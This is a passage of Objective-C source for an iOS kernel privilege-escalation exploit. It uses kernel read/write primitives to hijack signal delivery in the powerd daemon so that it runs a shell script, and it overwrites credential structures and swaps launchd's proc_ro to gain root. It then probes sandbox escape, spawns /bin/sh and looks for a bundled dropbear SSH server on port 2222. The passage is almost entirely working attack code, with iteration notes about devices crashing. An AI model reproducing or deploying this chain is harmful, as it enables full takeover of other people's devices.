                        @"S37_QUIESCE status=%d ops=%d", qst, b1bOps]];

                    // 3) x0 = la chaine, lr = _exit en filet
                    wF2B(tSaved + 0xf8, exitAddr);
                    int wAct = wF2B(actAddr, payloadAddr);
                    b1bOps += 2;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_ACT ps_sigact=%d ops=%d", wAct, b1bOps]];

                    // 4) capte et non masque
                    uint64_t w548 = 0;
                    rK(dp + 0x548, &w548, sizeof(w548));
                    rK(dp + 0x550, &w550, sizeof(w550));
                    have550 = 1;
                    b1bOps += 2;
                    wF2B(dp + 0x548,
                         w548 & ~((uint64_t)bit | ((uint64_t)bit << 32)));
                    wF2B(dp + 0x550, w550 | (uint64_t)bit);
                    b1bOps += 2;

                    rK(tUthread + 0xf0, sigw2, sizeof(sigw2));
                    haveSigw = 1;
                    b1bOps++;
                    wF2B(tUthread + 0xf0, sigw2[0] | ((uint64_t)bit << 32));
                    wF2B(tUthread + 0xf8, sigw2[1] & ~((uint64_t)bit << 32));
                    b1bOps += 2;

                    uint64_t astBase = 0;
                    int astOk = rK(tThread + 0x430, &astBase, sizeof(astBase));
                    b1bOps++;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_ARM ast=%d astBase=%#llx ops=%d", astOk, astBase,
                        b1bOps]];
                }

                // ---------- 2b) le second fil de powerd ----------
                // v181/v183 ont denombre au moins deux fils.  Le premier dort
                // depuis v194 ; on arme donc aussi le second, avec le signal 30
                // (bit 29), pour doubler les chances de livraison.
                uint64_t u2 = 0, th2 = 0, saved2 = 0, neon2 = 0;
                uint64_t sp2 = 0, pc2 = 0;
                uint32_t state2 = 0, siglist2 = 0;
                uint64_t frameSP2 = 0, payload2 = 0;
                uint32_t bit2 = 1U << 29;
                int haveThread2 = 0;
                if (safe(tUthread + 0x118)) {
                    uint64_t rawNext = 0;
                    if (rK(tUthread + 0x118, &rawNext, sizeof(rawNext)) ==
                        KRWStatusOK) {
                        b1bOps++;
                        u2 = dec39(rawNext);
                        if (safe(u2) && u2 != tUthread) {
                            th2 = u2 - 0x5d0;
                            rK(th2 + 0x1f0, &state2, sizeof(state2));
                            uint64_t rs2 = 0, rn2 = 0;
                            if (safe(th2 + 0x108)) {
                                rK(th2 + 0x108, &rs2, sizeof(rs2));
                                rK(th2 + 0x118, &rn2, sizeof(rn2));
                                b1bOps += 3;
                                saved2 = dec39(rs2);
                                neon2 = dec39(rn2);
                            }
                            uint64_t sg2[2] = {0, 0};
                            if (safe(u2 + 0xf0)) {
                                rK(u2 + 0xf0, sg2, sizeof(sg2));
                                b1bOps++;
                                siglist2 = (uint32_t)((sg2[0] >> 32) &
                                                     0xffffffffULL);
                            }
                            if (safe(saved2 + 0x100)) {
                                rK(saved2 + 0x100, &sp2, sizeof(sp2));
                                rK(saved2 + 0x108, &pc2, sizeof(pc2));
                                b1bOps += 2;
                            }
                            sp2 &= 0x7fffffffffULL;
                            pc2 &= 0x7fffffffffULL;
                            frameSP2 = (sp2 - 0x3d0 - 0x80) & ~0xfULL;
                            payload2 = frameSP2 + 0x1b0 + 16;
                            haveThread2 = (safe(neon2) && (neon2 & 0xf) == 0 &&
                                           frameSP2 > 0x10000 &&
                                           frameSP2 < sp2) ? 1 : 0;
                        }
                    }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_THREAD2 present=%d uthread=%#llx thread=%#llx "
                    @"etat=%#x siglist=%#x saved=%#llx neon=%#llx sp=%#llx "
                    @"pc=%#llx frameSP=%#llx charge=%#llx ops=%d",
                    haveThread2, u2, th2, state2, siglist2, saved2, neon2, sp2,
                    pc2, frameSP2, payload2, b1bOps]];

                if (canInject && haveThread2) {
                    uint64_t act2 = dp + 0x190 + 30 * 8;
                    uint64_t tramp2 = dp + 0x190 + 0x100 + 30 * 8;
                    void *sy2 = dlsym(RTLD_DEFAULT, "system");
                    uint64_t sysAddr2 = ((uint64_t)(uintptr_t)sy2) &
                        0x7fffffffffULL;
                    void *ex2 = dlsym(RTLD_DEFAULT, "_exit");
                    uint64_t exitAddr2 = ((uint64_t)(uintptr_t)ex2) &
                        0x7fffffffffULL;
                    int wt2 = wF2B(tramp2, sysAddr2);
                    b1bOps++;
                    char cmd2[200] = {0};
                    snprintf(cmd2, sizeof(cmd2), "sh %s",
                             scriptPath.fileSystemRepresentation);
                    size_t len2 = strlen(cmd2);
                    int nq2 = (int)((len2 + 1 + 7) / 8);
                    if (nq2 > 25) nq2 = 25;
                    uint64_t pl2[25];
                    memset(pl2, 0, sizeof(pl2));
                    memcpy(pl2, cmd2, len2);
                    int nW2 = 0;
                    for (int k = 0; k < nq2; k++) {
                        if (wF2B(neon2 + 16 + (uint64_t)k * 8, pl2[k]) ==
                            KRWStatusOK) {
                            nW2++;
                        }
                        b1bOps++;
                    }
                    krw_transport_quiesce(2000);
                    wF2B(saved2 + 0xf8, exitAddr2);
                    int wa2 = wF2B(act2, payload2);
                    b1bOps += 2;
                    uint64_t w548b = 0, w550b2 = 0;
                    rK(dp + 0x548, &w548b, sizeof(w548b));
                    rK(dp + 0x550, &w550b2, sizeof(w550b2));
                    b1bOps += 2;
                    wF2B(dp + 0x548,
                         w548b & ~((uint64_t)bit2 | ((uint64_t)bit2 << 32)));
                    wF2B(dp + 0x550, w550b2 | (uint64_t)bit2);
                    b1bOps += 2;
                    uint64_t sg2b[2] = {0, 0};
                    rK(u2 + 0xf0, sg2b, sizeof(sg2b));
                    b1bOps++;
                    wF2B(u2 + 0xf0, sg2b[0] | ((uint64_t)bit2 << 32));
                    wF2B(u2 + 0xf8, sg2b[1] & ~((uint64_t)bit2 << 32));
                    b1bOps += 2;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_ARM2 tramp=%d payload=%d/%d act=%d ops=%d",
                        wt2, nW2, nq2, wa2, b1bOps]];
                }

                // ---------- 3) le reveil : des notifications que powerd ecoute ----------
                uint64_t astBase = 0;
                int astOk = 0;
                if (safe(tThread + 0x430)) {
                    astOk = rK(tThread + 0x430, &astBase, sizeof(astBase));
                    b1bOps++;
                }
                static const char *const wakeNames[] = {
                    "com.apple.system.powerstate",
                    "com.apple.system.lowpowermode",
                    "com.apple.iokit.hid.displayStatus",
                    "com.apple.system.clock_set",
                    "com.apple.system.timezone",
                    "com.apple.system.config.network_change",
                    "com.apple.Terminus.wake",
                };
                const unsigned wakeCount =
                    sizeof(wakeNames) / sizeof(wakeNames[0]);
                unsigned wakeIndex = 0;
                unsigned wakePosts = 0;
                uint32_t firstNotify = notify_post(wakeNames[0]);
                wakePosts++;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_WAKE premier notify_post=%u noms=%u", firstNotify,
                    wakeCount]];

                // Reveil par SystemConfiguration : le fork ouvre une connexion
                // XPC a configd, ce qui met du trafic dans le systeme et
                // reveille des fils serveur.  On fait pareil, en tache de fond.
                dispatch_async(dispatch_get_global_queue(
                    QOS_CLASS_DEFAULT, 0), ^{
                    void *h = dlopen("/System/Library/Frameworks/"
                        "SystemConfiguration.framework/SystemConfiguration",
                        RTLD_NOW | RTLD_LOCAL);
                    if (!h) return;
                    typedef void *(*CreateFn)(CFAllocatorRef, CFStringRef,
                                             void *, void *);
                    typedef CFPropertyListRef (*CopyFn)(void *, CFStringRef);
                    CreateFn create = (CreateFn)dlsym(h, "SCDynamicStoreCreate");
                    CopyFn copy = (CopyFn)dlsym(h, "SCDynamicStoreCopyValue");
                    if (!create || !copy) return;
                    for (int i = 0; i < 60; i++) {
                        void *store = create(NULL,
                            CFSTR("com.apple.Terminus.wake"), NULL, NULL);
                        if (store) {
                            CFPropertyListRef v = copy(store,
                                CFSTR("State:/Network/Global/IPv4"));
                            if (v) CFRelease(v);
                            CFRelease(store);
                        }
                        usleep(500000);
                    }
                });

                CFAbsoluteTime tWake = CFAbsoluteTimeGetCurrent();
                int nextPoll = 0;
                while (CFAbsoluteTimeGetCurrent() - tWake < 60.0) {
                    notify_post(wakeNames[wakeIndex++ % wakeCount]);
                    wakePosts++;
                    usleep(200000);
                    double elapsed = CFAbsoluteTimeGetCurrent() - tWake;
                    if (elapsed < (nextPoll + 1) * 3.0) continue;
                    nextPoll++;
                    // NOUVEAU : on efface puis on repose le bit, pour que le
                    // noyau voie une nouvelle mise en file.  Un bit deja arme
                    // ne declenche plus rien.
                    uint64_t cur = 0;
                    if (safe(tUthread + 0xf0) &&
                        rK(tUthread + 0xf0, &cur, sizeof(cur)) ==
                            KRWStatusOK) {
                        b1bOps++;
                        wF2B(tUthread + 0xf0,
                             cur & ~((uint64_t)bit << 32));
                        b1bOps++;
                        wF2B(tUthread + 0xf0, cur | ((uint64_t)bit << 32));
                        b1bOps++;
                    }
                    if (astOk == KRWStatusOK) {
                        wF2B(tThread + 0x430, astBase | (0x80ULL << 32));
                        b1bOps++;
                    }
                    uint64_t chk = 0;
                    uint32_t sl1 = 0, sl2 = 0;
                    int lu1 = 0, lu2 = 0;
                    if (safe(tUthread + 0xf0) &&
                        rK(tUthread + 0xf0, &chk, sizeof(chk)) ==
                            KRWStatusOK) {
                        b1bOps++;
                        sl1 = (uint32_t)((chk >> 32) & 0xffffffffULL);
                        lu1 = (sl1 & bit) ? 0 : 1;
                    }
                    if (haveThread2 && safe(u2 + 0xf0)) {
                        uint64_t chk2 = 0;
                        if (rK(u2 + 0xf0, &chk2, sizeof(chk2)) ==
                            KRWStatusOK) {
                            b1bOps++;
                            sl2 = (uint32_t)((chk2 >> 32) & 0xffffffffULL);
                            lu2 = (sl2 & bit2) ? 0 : 1;
                        }
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_WAIT t=%.0f s posts=%u fil1=%#x livre1=%d "
                        @"fil2=%#x livre2=%d ops=%d", elapsed, wakePosts,
                        sl1, lu1, sl2, lu2, b1bOps]];
                    if (lu1 || lu2) { delivered = 1; break; }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_WAKE_FIN posts=%u livre=%d", wakePosts, delivered]];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_FIRE livre=%d ops=%d", delivered, b1bOps]];
                usleep(6000000);

                // ---------- 4) nettoyage : seulement si la livraison a eu lieu ----------
                if (inject && delivered) {
                    wF2B(actAddr, 0);
                    wF2B(trampAddr, 0);
                    if (have550) {
                        wF2B(dp + 0x550, w550);
                    }
                    if (haveSigw) {
                        wF2B(tUthread + 0xf0, sigw2[0]);
                    }
                    b1bOps += 4;
                    uint64_t chkAct = 0, chkTramp = 0, chkSig = 0;
                    rK(actAddr, &chkAct, sizeof(chkAct));
                    rK(trampAddr, &chkTramp, sizeof(chkTramp));
                    rK(tUthread + 0xf0, &chkSig, sizeof(chkSig));
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_CLEAN livre=1 ps_sigact=%#llx ps_trampact=%#llx "
                        @"siglist=%#x ops=%d", chkAct, chkTramp,
                        (uint32_t)((chkSig >> 32) & 0xffffffffULL), b1bOps]];
                } else if (inject) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_LAISSE_ARME livre=0 — le signal reste arme "
                        @"dans %d ; relancer avec KRW_INJECT=0 pour relever",
                        targetPid]];
                }

                // ---------- 5) le port 2222 repond-il ? ----------
                {
                    int s = socket(AF_INET, SOCK_STREAM, 0);
                    struct sockaddr_in sa;
                    memset(&sa, 0, sizeof(sa));
                    sa.sin_len = sizeof(sa);
                    sa.sin_family = AF_INET;
                    sa.sin_port = htons(2222);
                    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                    int c = (s >= 0)
                        ? connect(s, (struct sockaddr *)&sa, sizeof(sa)) : -1;
                    int e = errno;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S37_PORT2222 rc=%d errno=%d", c, e]];
                    if (s >= 0) close(s);
                }

                // ---------- 6) la preuve ----------
                NSString *content = nil;
                if (proofPath) {
                    content = [NSString stringWithContentsOfFile:proofPath
                                                       encoding:NSUTF8StringEncoding
                                                          error:nil];
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S37_PROOF present=%d contenu=%@", content ? 1 : 0,
                    content ?: @"(absent)"]];
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S37_RESULT ops=%d budget=%d", b1bOps, B1B_BUDGET]];
        }
    b1b_done:;
    } else {
        [self writeRunLog:@"B1b_SYNC SKIP no proc/ucred or no f2b"];
    }
    [self append:[NSString stringWithFormat:
        @"B1b v200: space=%#llx tbl=%#llx free=%d ltPort=%#llx ops=%d",
        ipcSpace, ipcTable, freeIdx, launchdPort, b1bOps]];

    // B2: Choose escalation target (kernel_task PID 0 preferred, launchd PID 1 fallback)
    uint64_t targetProcRo = 0;
    NSString *targetName = @"none";
    if ([self chainLooksLikeKernelPointer:kernelProcRo] && kernelUID == 0) {
        targetProcRo = kernelProcRo;
        targetName = @"kernel_task(0)";
    } else if ([self chainLooksLikeKernelPointer:launchdProcRo] &&
               [self chainLooksLikeKernelPointer:launchdUcred]) {
        // v89: skip uid re-read — launchd is ALWAYS uid=0 (confirmed v85, v88).
        // Saves ~2 ANE ops for the B3 escalation write.
        targetProcRo = launchdProcRo;
        targetName = @"launchd(1)";
    }
    fprintf(stderr, "INTEGRAL B2: target=%s procRo=%llx\n",
        [targetName UTF8String], (unsigned long long)targetProcRo);
    [self append:[NSString stringWithFormat:
        @"B2 target=%@ target_proc_ro=%#llx writeTestOK=%d",
        targetName, targetProcRo, writeTestOK ? 1 : 0]];
    // v91: synchronous log write — no ANE ops between A5 and B3 means the
    // main queue never pumps, so dispatch_async append: blocks stay queued.
    // writeRunLog: bypasses the queue and fsyncs directly.
    [self writeRunLog:[NSString stringWithFormat:
        @"B2_SYNC target=%@ proc_ro=%#llx writeOK=%d heapOK=%d",
        targetName, targetProcRo, writeTestOK ? 1 : 0, heapWriteOK ? 1 : 0]];

    // v65: no bulk session to end — kread64 path, no KBULK

    // v95: B3 SKIPPED — no escalation write this run.
    // Purpose: measure granularity only. Avoids device reboot.
    int writeStatus = KRWStatusInvalidArgument;
    BOOL socketActive = krw_is_socket_carrier_active();
    BOOL f2bReady = krw_is_f2b_available();
    [self writeRunLog:@"B3_SYNC SKIP v103 (escalation in B1b)"];
    [self append:@"B3 SKIP (v103: escalation in B1b)"];

    // v97: B3b SKIPPED — proc_ro is ZONE_RO (confirmed: v96 B3b killed device,
    // plus XNU source shows proc_ro is in a read-only zone like ucred).
    [self writeRunLog:@"B3b_SYNC SKIP v103 — proc_ro is ZONE_RO (v96+v98 deaths)"];
    [self append:@"B3b SKIP (v103: proc_ro ZONE_RO, v96+v98 deaths)"];

    [self append:[NSString stringWithFormat:
        @"=== PHASE B COMPLETE === escalated=%d", escalated ? 1 : 0]];

    // ============================================================
    // PHASE C — capabilities (after escalation, or still as mobile)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE C === capabilities (uid=%u)\n",
        (uint32_t)getuid());
    [self append:[NSString stringWithFormat:
        @"=== PHASE C: capabilities (uid=%u) ===", (uint32_t)getuid()]];

    // C1: File writes outside container
    NSArray<NSString *> *paths = @[
        @"/private/var/mobile/krw_cap.txt",
        @"/private/var/tmp/krw_cap.txt",
        @"/private/var/mobile/Media/krw_cap.txt",
        @"/private/var/mobile/Library/krw_cap.txt",
        @"/private/var/db/krw_cap.txt",
        @"/usr/local/krw_cap.txt",
    ];
    for (NSString *path in paths) {
        int fd = open(path.fileSystemRepresentation,
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int err = errno;
        fprintf(stderr, "INTEGRAL C1: write %s fd=%d errno=%d\n",
            path.fileSystemRepresentation, fd, err);
        [self append:[NSString stringWithFormat:
            @"C1 write %@ fd=%d errno=%d", path, fd, err]];
        if (fd >= 0) {
            close(fd);
            unlink(path.fileSystemRepresentation);
        }
    }

    // C2: bind() on 127.0.0.1:2222 and 0.0.0.0:2222
    int sock1 = socket(AF_INET, SOCK_STREAM, 0);
    if (sock1 >= 0) {
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_len = sizeof(addr);
        addr.sin_family = AF_INET;
        addr.sin_port = htons(2222);
        addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        int b1 = bind(sock1, (struct sockaddr *)&addr, sizeof(addr));
        int e1 = errno;
        fprintf(stderr, "INTEGRAL C2: bind 127.0.0.1:2222 rc=%d errno=%d\n", b1, e1);
        [self append:[NSString stringWithFormat:
            @"C2 bind 127.0.0.1:2222 rc=%d errno=%d", b1, e1]];
        if (b1 == 0) {
            int l1 = listen(sock1, 4);
            [self append:[NSString stringWithFormat:
                @"C2 listen rc=%d errno=%d", l1, errno]];
        }
        close(sock1);
    }
    int sock2 = socket(AF_INET, SOCK_STREAM, 0);
    if (sock2 >= 0) {
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_len = sizeof(addr);
        addr.sin_family = AF_INET;
        addr.sin_port = htons(2222);
        addr.sin_addr.s_addr = htonl(INADDR_ANY);
        int b2 = bind(sock2, (struct sockaddr *)&addr, sizeof(addr));
        int e2 = errno;
        fprintf(stderr, "INTEGRAL C2: bind 0.0.0.0:2222 rc=%d errno=%d\n", b2, e2);
        [self append:[NSString stringWithFormat:
            @"C2 bind 0.0.0.0:2222 rc=%d errno=%d", b2, e2]];
        close(sock2);
    }

    // C3: posix_spawn /bin/sh -c "id" with captured output
    {
        int pipefd[2];
        if (pipe(pipefd) == 0) {
            posix_spawn_file_actions_t actions;
            posix_spawn_file_actions_init(&actions);
            posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDOUT_FILENO);
            posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDERR_FILENO);
            posix_spawn_file_actions_addclose(&actions, pipefd[0]);

            char *argv[] = {"/bin/sh", "-c", "id", NULL};
            char *envp[] = {NULL};
            pid_t child = 0;
            int spawnErr = posix_spawn(&child, "/bin/sh", &actions, NULL, argv, envp);
            posix_spawn_file_actions_destroy(&actions);
            close(pipefd[1]);

            char buf[512];
            memset(buf, 0, sizeof(buf));
            ssize_t nr = 0;
            if (spawnErr == 0) {
                nr = read(pipefd[0], buf, sizeof(buf) - 1);
                int wstatus = 0;
                waitpid(child, &wstatus, 0);
                fprintf(stderr, "INTEGRAL C3: spawn ok pid=%d nr=%zd exit=%d output=[%s]\n",
                    child, nr, WEXITSTATUS(wstatus), buf);
                [self append:[NSString stringWithFormat:
                    @"C3 posix_spawn /bin/sh ok pid=%d exit=%d output=[%s]",
                    child, WEXITSTATUS(wstatus), buf]];
            } else {
                fprintf(stderr, "INTEGRAL C3: spawn FAIL errno=%d\n", spawnErr);
                [self append:[NSString stringWithFormat:
                    @"C3 posix_spawn FAIL errno=%d", spawnErr]];
            }
            close(pipefd[0]);
        }
    }

    // C4: Try dropbear from bundle
    if (dropbearBundle || dropbearAux) {
        NSString *dbPath = dropbearAux ?: dropbearBundle;
        int dbExec = access(dbPath.fileSystemRepresentation, X_OK);
        fprintf(stderr, "INTEGRAL C4: dropbear=%s exec=%d\n",
            dbPath.UTF8String, dbExec == 0);
        [self append:[NSString stringWithFormat:
            @"C4 dropbear %@ exec=%d", dbPath, dbExec == 0 ? 1 : 0]];
    } else {
        [self append:@"C4 dropbear NOT in bundle"];
    }

    // C5: mobileprovision check
    NSString *profile = [[NSBundle mainBundle]
        pathForResource:@"embedded" ofType:@"mobileprovision"];
    [self append:[NSString stringWithFormat:@"C5 mobileprovision=%@",
        profile ? @"present" : @"absent"]];

    [self append:[NSString stringWithFormat:
        @"=== PHASE C COMPLETE === uid=%u", (uint32_t)getuid()]];

    // ============================================================
    // PHASE D — risky fallback (only if B3 failed)
    // ============================================================
    if (!escalated && [self chainLooksLikeKernelPointer:launchdProcRo] &&
        [self chainLooksLikeKernelPointer:myProcRo] && p) {
        fprintf(stderr, "INTEGRAL: === PHASE D === launchd p_ro swap fallback\n");
        [self append:@"=== PHASE D: launchd p_ro swap fallback ==="];

        BOOL d1Heap = ((p + 0x18) >> 32) != (scratch >> 32);
        if (d1Heap && !socketActive) {
            [self append:[NSString stringWithFormat:
                @"D1 BLOCKED proc+0x18=%#llx is HEAP, socket carrier INACTIVE",
                p + 0x18]];
            [self append:@"=== PHASE D COMPLETE === escalated=0 (blocked by H18)"];
        } else {

        uint64_t savedProcRo = myProcRo;
        fprintf(stderr, "INTEGRAL D1: SWAP proc+0x18 (%llx): %llx -> %llx (launchd)\n",
            (unsigned long long)(p + 0x18),
            (unsigned long long)myProcRo, (unsigned long long)launchdProcRo);
        [self append:[NSString stringWithFormat:
            @"D1 SWAP proc=%#llx +0x18: %#llx -> %#llx (launchd proc_ro)",
            p, myProcRo, launchdProcRo]];
        int swapStatus;
        if (socketActive) {
            swapStatus = krw_kwritebuf(p + 0x18, &launchdProcRo,
                                       sizeof(launchdProcRo));
        } else {
            swapStatus = krw_kwrite64_exact(p + 0x18, launchdProcRo);
        }
        fprintf(stderr, "INTEGRAL D1: swap status=%d\n", swapStatus);
        [self append:[NSString stringWithFormat:@"D1 swap status=%d error=%@",
            swapStatus,
            swapStatus == KRWStatusOK ? @"none" : krw_last_error()]];

        if (swapStatus == KRWStatusOK) {
            uint32_t dUID = (uint32_t)getuid();
            uint32_t dEUID = (uint32_t)geteuid();
            uint32_t dGID = (uint32_t)getgid();
            escalated = (dUID == 0);
            fprintf(stderr, "INTEGRAL D1: RESULT uid=%u euid=%u gid=%u root=%d\n",
                dUID, dEUID, dGID, escalated ? 1 : 0);
            [self append:[NSString stringWithFormat:
                @"D1 uid=%u euid=%u gid=%u ROOT=%d", dUID, dEUID, dGID,
                escalated ? 1 : 0]];

            if (escalated) {
                [self append:@"D1 ROOT via launchd swap — running C again"];
                // Re-run capability matrix with root
                for (NSString *path in paths) {
                    int fd = open(path.fileSystemRepresentation,
                                  O_CREAT | O_WRONLY | O_TRUNC, 0644);
                    int err = errno;
                    [self append:[NSString stringWithFormat:
                        @"D-C1 write %@ fd=%d errno=%d", path, fd, err]];
                    if (fd >= 0) { close(fd); unlink(path.fileSystemRepresentation); }
                }
            }

            if (!escalated) {
                fprintf(stderr, "INTEGRAL D2: RESTORE proc+0x18 -> %llx\n",
                    (unsigned long long)savedProcRo);
                [self append:[NSString stringWithFormat:
                    @"D2 RESTORE proc+0x18 -> %#llx", savedProcRo]];
                int restoreStatus;
                if (socketActive) {
                    restoreStatus = krw_kwritebuf(p + 0x18, &savedProcRo,
                                                  sizeof(savedProcRo));
                } else {
                    restoreStatus = krw_kwrite64_exact(p + 0x18, savedProcRo);
                }
                [self append:[NSString stringWithFormat:
                    @"D2 restore status=%d", restoreStatus]];
            }
        }
        [self append:[NSString stringWithFormat:
            @"=== PHASE D COMPLETE === escalated=%d", escalated ? 1 : 0]];
        } // end of else (d1Heap && !socketActive)
    } else if (escalated) {
        [self append:@"=== PHASE D SKIP (already root) ==="];
    } else {
        [self append:@"=== PHASE D SKIP (no valid fallback target) ==="];
    }

    // ============================================================
    // FINAL SUMMARY
    // ============================================================
    uint32_t finalUID = (uint32_t)getuid();
    uint32_t finalEUID = (uint32_t)geteuid();
    uint32_t finalGID = (uint32_t)getgid();
    fprintf(stderr, "INTEGRAL: FINAL uid=%u euid=%u gid=%u root=%d\n",
        finalUID, finalEUID, finalGID, finalUID == 0 ? 1 : 0);
    [self append:[NSString stringWithFormat:
        @"=== FINAL uid=%u euid=%u gid=%u ROOT=%d ===",
        finalUID, finalEUID, finalGID, finalUID == 0 ? 1 : 0]];

    // v68: end the KBULK session kept alive from krw_init.
    krw_kread_bulk_session_end();

    return finalUID == 0 ? KRWStatusOK : KRWStatusVerificationFailed;
}

- (int)runWriteTestProbe
{
    KRWInfo info = krw_info();
    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"WRITE bulk session begin failed: %@", krw_last_error()]];
        return status;
    }

    uint32_t currentUID = (uint32_t)getuid();
    uint32_t currentEUID = (uint32_t)geteuid();

    // ---- 1. Chaine (lecture seule) ----
    uint64_t c = 0, t = 0, p = 0, thread = 0, tro = 0, credential = 0;
    BOOL resolved = [self chainResolveFull:getpid() c:&c t:&t p:&p
                                    thread:&thread tro:&tro
                               credential:&credential];
    [self append:[NSString stringWithFormat:
        @"WRITE chain ok=%d C=%#llx T=%#llx P=%#llx thread=%#llx tro=%#llx "
        @"credential=%#llx uid=%u",
        resolved ? 1 : 0, c, t, p, thread, tro, credential, currentUID]];

    uint64_t rootC = 0, rootT = 0, rootP = 0, rootThread = 0, rootTro = 0;
    uint64_t rootCredential = 0;
    BOOL rootResolved = [self chainResolveFull:1 c:&rootC t:&rootT p:&rootP
                                        thread:&rootThread tro:&rootTro
                                   credential:&rootCredential];
    [self append:[NSString stringWithFormat:
        @"WRITE root chain ok=%d P=%#llx tro=%#llx credential=%#llx",
        rootResolved ? 1 : 0, rootP, rootTro, rootCredential]];

    // ---- 2. Credential du processus : proc+0x18 -> p_ro -> p_ro+0x30 ----
    uint64_t procRo = 0;
    int sProcRo = p ? krw_kreadbuf(p + 0x18, &procRo, sizeof(procRo))
                    : KRWStatusInvalidArgument;
    [self append:[NSString stringWithFormat:
        @"WRITE proc P=%#llx P+0x18=%#llx status=%d", p, procRo, sProcRo]];
    uint64_t procCredential = 0;
    if ([self chainLooksLikeKernelPointer:procRo]) {
        int sProcCred = krw_kreadbuf(procRo + 0x30, &procCredential,
                                     sizeof(procCredential));
        [self append:[NSString stringWithFormat:
            @"WRITE proc_ro=%#llx proc_ro+0x30=%#llx status=%d", procRo,
            procCredential, sProcCred]];
    }

    // ---- 3. Fenetre du credential (12 mots) ----
    uint8_t window[0x60];
    memset(window, 0, sizeof(window));
    int windowStatus = KRWStatusInvalidArgument;
    if ([self chainLooksLikeKernelPointer:procCredential]) {
        windowStatus = krw_kreadbuf(procCredential, window, sizeof(window));
        [self append:[NSString stringWithFormat:
            @"WRITE ucred window base=%#llx status=%d", procCredential,
            windowStatus]];
        for (unsigned off = 0; off + 8 <= sizeof(window); off += 8) {
            uint64_t word = 0;
            memcpy(&word, window + off, 8);
            [self append:[NSString stringWithFormat:
                @"WRITE ucred+%#x = %#llx (low=%u high=%u)", off, word,
                (uint32_t)(word & 0xffffffffULL), (uint32_t)(word >> 32)]];
        }
    }

    // ---- 4. Balayage du struct proc : ou sont les champs d'identite ? ----
    if (p) {
        uint8_t procBytes[0x400];
        memset(procBytes, 0, sizeof(procBytes));
        int procStatus = krw_kreadbuf(p, procBytes, sizeof(procBytes));
        [self append:[NSString stringWithFormat:
            @"WRITE proc dump status=%d size=%#zx", procStatus,
            sizeof(procBytes)]];
        for (unsigned off = 0; off + 4 <= sizeof(procBytes); off += 4) {
            uint32_t word = 0;
            memcpy(&word, procBytes + off, 4);
            if (word == currentUID) {
                [self append:[NSString stringWithFormat:
                    @"WRITE proc uid32 at +%#x", off]];
            }
        }
    }

    // ---- 5. Test du store exact ----
    uint64_t scratch = info.reversibleScratchBase;
    size_t scratchSize = info.reversibleScratchSize;
    [self append:[NSString stringWithFormat:
        @"WRITE scratch base=%#llx size=%#zx capabilities=%#llx", scratch,
        scratchSize, info.capabilities]];
    if (!scratch || scratchSize < 0x40) {
        [self append:@"WRITE aborted: pas de scratch reversible"];
        krw_kread_bulk_session_end();
        return KRWStatusInvalidArgument;
    }

    uint64_t target = scratch;
    uint64_t original = 0;
    int readStatus = krw_kreadbuf(target, &original, sizeof(original));
    [self append:[NSString stringWithFormat:
        @"WRITE target=%#llx baseline=%#llx read=%d", target, original,
        readStatus]];
    if (readStatus != KRWStatusOK) {
        krw_kread_bulk_session_end();
        return KRWStatusVerificationFailed;
    }

    const uint64_t pattern = UINT64_C(0x1122334455667788);
    uint64_t back = 0;
    int writeStatus = krw_kwrite64_observed(target, pattern);
    back = 0;
    krw_kreadbuf(target, &back, sizeof(back));
    [self append:[NSString stringWithFormat:
        @"WRITE TEST pattern status=%d back=%#llx match=%d", writeStatus, back,
        back == pattern ? 1 : 0]];

    int maxStatus = krw_kmax64(target, pattern);
    back = 0;
    krw_kreadbuf(target, &back, sizeof(back));
    [self append:[NSString stringWithFormat:
        @"WRITE TEST max status=%d back=%#llx match=%d", maxStatus, back,
        back == pattern ? 1 : 0]];

    BOOL exactWorks = (writeStatus == KRWStatusOK) &&
        (maxStatus == KRWStatusOK);
    [self append:[NSString stringWithFormat:
        @"WRITE TEST summary exact=%d max=%d", exactWorks ? 1 : 0,
        maxStatus == KRWStatusOK ? 1 : 0]];
    if (!exactWorks) {
        [self append:@"WRITE aborted: store exact non fiable, pas d'escalade"];
        krw_kread_bulk_session_end();
        return KRWStatusVerificationFailed;
    }

    // ---- 6. Escalade : ecrire (euid << 32) | 0 dans l'ucred du processus ----
    uint32_t newUID = currentUID;
    unsigned attempts = 0;
    unsigned candidates = 0;
    if (windowStatus == KRWStatusOK &&
        [self chainLooksLikeKernelPointer:procCredential]) {
        for (unsigned off = 0; off + 8 <= sizeof(window) && attempts < 4;
             off += 8) {
            uint64_t word = 0;
            memcpy(&word, window + off, 8);
            uint32_t low = (uint32_t)(word & 0xffffffffULL);
            if (low != currentUID) continue;
            ++candidates;
            uint64_t wanted = word & UINT64_C(0xffffffff00000000);
            if (wanted == 0) wanted = UINT64_C(0xffffffff00000000);
            uint64_t address = procCredential + (uint64_t)off;
            [self append:[NSString stringWithFormat:
                @"WRITE ESCALATION try=%u address=%#llx word=%#llx wanted=%#llx",
                attempts, address, word, wanted]];
            int escalateStatus = krw_kwrite64_observed(address, wanted);
            uint64_t backWord = 0;
            krw_kreadbuf(address, &backWord, sizeof(backWord));
            newUID = (uint32_t)getuid();
            [self append:[NSString stringWithFormat:
                @"WRITE ESCALATION status=%d back=%#llx getuid=%u euid=%u "
                @"gid=%u", escalateStatus, backWord, newUID,
